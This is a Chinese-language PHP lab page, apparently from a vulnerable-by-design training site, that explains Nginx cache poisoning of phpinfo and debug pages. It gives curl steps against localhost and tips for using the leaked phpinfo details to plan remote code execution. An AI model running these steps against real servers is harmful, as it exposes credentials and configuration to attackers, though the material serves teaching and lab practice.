<?php session_start(); ?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+🔧 缓存投毒→敏感信息泄露</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#00cc66;border-bottom:2px solid #00cc66;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #00cc66;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 🔧 缓存投毒 → 敏感信息泄露</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>Nginx缓存了phpinfo、错误信息、Dbug页面等包含敏感内容的响应。攻击者通过一次请求让Nginx缓存这些信息，后续所有用户都能访问到原本需要特定条件才能看到的系统配置。</p>
    </div>

    <div class="exploit">
        <h3>💥 攻击步骤</h3>
        <pre>
# ===== 步骤1: 访问phpinfo =====
curl "http://localhost/debug/?phpinfo=1"
# Nginx缓存了这个包含完整phpinfo的页面

# ===== 步骤2: 验证缓存 =====
curl -I "http://localhost/debug/?phpinfo=1"
# 查看 X-Cache-Status: HIT

# ===== 步骤3: 任意用户访问缓存 =====
# 不需要?phpinfo=1，只要缓存键匹配就能拿到phpinfo
# phpinfo包含:
# - 环境变量(可能包含密钥/密码)
# - 数据库连接信息
# - 可写目录路径
# - disable_functions 列表(知道哪些函数被禁)


# ===== 技巧: 投毒无参数的调试页面 =====
# 如果调试页面默认显示敏感信息:
curl "http://localhost/debug/"
# Nginx缓存了这个调试页面
# 所有用户访问 /debug/ 都能看到服务器配置、Cookie、Session等


# ===== 高级: 通过phpinfo确认环境后执行针对性攻击 =====
# phpinfo中可以看到:
# - disable_functions: 知道哪些函数被禁，选其他方式RCE
# - open_basedir: 知道哪些目录可写
# - 加载的扩展: 如imagick → 可尝试ImageMagick RCE
# - 环境变量: 可能包含数据库密码、API密钥</pre>
    </div>

    <div class="card">
        <h3>🛡️ phpinfo的十大敏感信息</h3>
        <table style="width:100%;border-collapse:collapse;">
            <tr style="background:#1e2a45;"><th>#</th><th>信息项</th><th>危害</th></tr>
            <tr><td>1</td><td>DOCUMENT_ROOT</td><td>知道Web根目录路径</td></tr>
            <tr><td>2</td><td>disable_functions</td><td>知道哪些函数被禁用，选择绕过方式</td></tr>
            <tr><td>3</td><td>open_basedir</td><td>知道文件访问限制</td></tr>
            <tr><td>4</td><td>$_SERVER变量</td><td>IP、端口、请求头等</td></tr>
            <tr><td>5</td><td>MySQL connection info</td><td>数据库连接凭证</td></tr>
            <tr><td>6</td><td>Loaded Configuration</td><td>PHP配置详情</td></tr>
            <tr><td>7</td><td>Environment</td><td>系统环境变量（可能含密钥）</td></tr>
            <tr><td>8</td><td>PHP Credits</td><td>PHP版本信息</td></tr>
            <tr><td>9</td><td>Registered Stream Filters</td><td>可用流过滤器</td></tr>
            <tr><td>10</td><td>Apache Environment</td><td>Apache环境变量</td></tr>
        </table>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../debug/" style="color:#ffaa00;">→ 前往Debug模块</a></p>
</div>
</body>
</html>
